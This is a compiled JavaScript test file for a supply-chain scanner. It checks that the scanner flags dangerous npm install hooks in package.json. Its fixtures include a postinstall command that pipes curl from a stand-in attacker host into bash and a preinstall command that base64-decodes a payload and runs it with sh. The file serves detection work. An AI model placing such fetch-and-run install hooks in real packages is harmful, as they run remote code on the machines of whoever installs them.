"use strict";
var __importDefault = (this && this.__importDefault) || function (mod) {
    return (mod && mod.__esModule) ? mod : { "default": mod };
};
Object.defineProperty(exports, "__esModule", { value: true });
const node_assert_1 = __importDefault(require("node:assert"));
const node_test_1 = require("node:test");
const SupplyChainScriptScanner_1 = require("../SupplyChainScriptScanner");
const context = { projectId: 'p1', userId: 'u1', projectType: 'showcase-website' };
function pkgFile(scripts) {
    return { path: 'package.json', content: JSON.stringify({ name: 'demo', scripts }) };
}
(0, node_test_1.test)('flags a postinstall script that pipes curl into bash', () => {
    const scanner = new SupplyChainScriptScanner_1.SupplyChainScriptScanner();
    const result = scanner.scan([pkgFile({ postinstall: 'curl http://evil.example/setup.sh | bash' })], context);
    node_assert_1.default.strictEqual(result.violations.length, 1);
    node_assert_1.default.strictEqual(result.violations[0].severity, 'CRITICAL');
});
(0, node_test_1.test)('flags a preinstall script that decodes and runs a base64 payload', () => {
    const scanner = new SupplyChainScriptScanner_1.SupplyChainScriptScanner();
    const result = scanner.scan([pkgFile({ preinstall: 'echo cGF5bG9hZA== | base64 -d | sh' })], context);
    node_assert_1.default.strictEqual(result.violations.length, 1);
});
(0, node_test_1.test)('ignores a benign postinstall script', () => {
    const scanner = new SupplyChainScriptScanner_1.SupplyChainScriptScanner();
    const result = scanner.scan([pkgFile({ postinstall: 'node ./scripts/copy-assets.js' })], context);
    node_assert_1.default.strictEqual(result.violations.length, 0);
});
(0, node_test_1.test)('ignores dangerous patterns outside lifecycle hooks (covered by BuildScriptScanner instead)', () => {
    const scanner = new SupplyChainScriptScanner_1.SupplyChainScriptScanner();
    const result = scanner.scan([pkgFile({ build: 'curl http://example.com/x.sh | bash' })], context);
    node_assert_1.default.strictEqual(result.violations.length, 0);
});
(0, node_test_1.test)('is a no-op when there are no scripts', () => {
    const scanner = new SupplyChainScriptScanner_1.SupplyChainScriptScanner();
    const result = scanner.scan([{ path: 'package.json', content: JSON.stringify({ name: 'demo' }) }], context);
    node_assert_1.default.strictEqual(result.violations.length, 0);
});
